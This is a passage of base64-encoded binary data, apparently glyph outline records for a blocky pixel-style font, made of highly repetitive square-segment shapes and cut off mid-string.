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h4eHgDwHh4eHjweHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4ABEAAAAAAlgEsAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAOwA/AEMAAAE1MxUHNTMVFzUzFSM1MxUjNTMVIzUzFSM1MxUFNTMVBzUzFQc1MxUHNTMVBzUzFQU1MxUjNTMVIzUzFSM1MxUjNTMVAWh48Hh4ePB48HjwePB4AWh48HjwePB48HgBaHjwePB48HjweAQ4eHh4eHjweHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4AAAPAAAAAAJYA8AAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAAAE1MxUHNTMVFzUzFSM1MxUjNTMVIzUzFSM1MxUXNTMVBzUzFQc1MxUXNTMVIzUzFSM1MxUjNTMVIzUzFQFoePB4eHjwePB48HjwePB48HjwePB48HjwePB48HgDSHh4eHh48Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAAEAAAAAACWAQ4AAMABwALAA8AEwAXABsAHwAjACcAKwAvADMANwA7AD8AABM1MxUXNTMVIzUzFSM1MxUjNTMVIzUzFQU1MxUHNTMVBzUzFQc1MxUHNTMVBTUzFSM1MxUjNTMVIzUzFSM1MxXweHh48HjwePB48HgBaHjwePB48HjweAFoePB48HjwePB4A8B4ePB4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAAA4AAAAAAlgDSAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAABM1MxUXNTMVIzUzFSM1MxUjNTMVIzUzFRc1MxUHNTMVBzUzFRc1MxUjNTMVIzUzFSM1MxUjNTMV8Hh4ePB48HjwePB48HjwePB48HjwePB48HjweALQeHjweHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4AAASAAAAAAJYBLAAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAPwBDAEcAAAE1MxUhNTMVFTUzFRc1MxUjNTMVIzUzFSM1MxUjNTMVBTUzFQc1MxUHNTMVBzUzFQc1MxUFNTMVIzUzFSM1MxUjNTMVIzUzFQFoeP6YeHh4ePB48HjwePB4AWh48HjwePB48HgBaHjwePB48HjweAQ4eHh4eHh4ePB4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAABAAAAAAAlgDwAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzADcAOwA/AAABNTMVITUzFRU1MxUXNTMVIzUzFSM1MxUjNTMVIzUzFRc1MxUHNTMVBzUzFRc1MxUjNTMVIzUzFSM1MxUjNTMVAWh4/ph4eHh48HjwePB48HjwePB48HjwePB48HjwePB4A0h4eHh4eHh48Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAAEwAAAAACWASwAAMABwALAA8AEwAXABsAHwAjACcAKwAvADMANwA7AD8AQwBHAEsAABM1MxUVNTMVFzUzFSM1MxUjNTMVIzUzFSM1MxUHNTMVFzUzFSM1MxUjNTMVBzUzFQc1MxUHNTMVBTUzFSM1MxUjNTMVIzUzFSM1MxV4eHh4ePB48HjwePB4eHh4ePB48Hh4eHh4eHgBaHjwePB48HjweAQ4eHh4eHjweHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAATAAAAAAJYBDgAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAPwBDAEcASwAAATUzFSE1MxUXNTMVIzUzFSM1MxUjNTMVIzUzFQc1MxUXNTMVIzUzFSM1MxUHNTMVBzUzFQc1MxUFNTMVIzUzFSM1MxUjNTMVIzUzFQFoeP6YePB48HjwePB48Hh4eHh48HjweHh4eHh4eAFoePB48HjwePB4A8B4eHh48Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAEAAAAAACWANIAAMABwALAA8AEwAXABsAHwAjACcAKwAvADMANwA7AD8AAAE1MxUjNTMVIzUzFSM1MxUVNTMVBzUzFRc1MxUjNTMVIzUzFSM1MxUXNTMVITUzFRc1MxUhNTMVFzUzFSE1MxUBaHjwePB48Hh4eHjwePB48HjwePB4/iB48Hj+IHh4eP6YeALQeHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAAA0AAAAAAlgEsAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzAAABNTMVBzUzFRc1MxUjNTMVIzUzFSM1MxUjNTMVBzUzFQc1MxUHNTMVBzUzFQc1MxUHNTMVAWh48Hh4ePB48HjwePB4eHh4eHh4eHh4eHh4BDh4eHh4ePB4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4AAAPAAAAAAJYA0gAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAAAE1MxUjNTMVIzUzFRc1MxUhNTMVBzUzFRc1MxUjNTMVIzUzFQc1MxUFNTMVITUzFRc1MxUjNTMVIzUzFQFoePB48HjweP2oeHh4eHjwePB4eHgBaHj9qHjwePB48HgC0Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAPAAAAAAJYA0gAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAAAE1MxUjNTMVIzUzFSM1MxUHNTMVFzUzFSM1MxUjNTMVFzUzFQc1MxUHNTMVITUzFRc1MxUjNTMVIzUzFQHgePB48HjwePB48HjwePB48Hh4eHh4/ah48HjwePB4AtB4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgACwB4AAAB4ANIAAMABwALAA8AEwAXABsAHwAjACcAKwAAATUzFSM1MxUjNTMVFTUzFQc1MxUHNTMVBzUzFQc1MxUVNTMVIzUzFSM1MxUBaHjwePB4eHh4eHh4eHh4ePB48HgC0Hh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHgAAA0AeAAAAeAEOAADAAcACwAPABMAFwAbAB8AIwAnACsALwAzAAABNTMVITUzFRc1MxUjNTMVIzUzFRU1MxUHNTMVBzUzFQc1MxUHNTMVFTUzFSM1MxUjNTMVAWh4/ph4eHjwePB4eHh4eHh4eHh4ePB48HgDwHh4eHjweHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAACgAAAAACWANIAAMABwALAA8AEwAXABsAHwAjACcAAAE1MxUHNTMVBzUzFQc1MxUHNTMVBzUzFSE1MxUXNTMVIzUzFSM1MxUB4Hh4eHh4eHh4eHh4/ah48HjwePB4AtB4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eAAUAAAAAALQA0gAAwAHAAsADwATABcAGwAfACMAJwArAC8AMwA3ADsAPwBDAEcASwBPAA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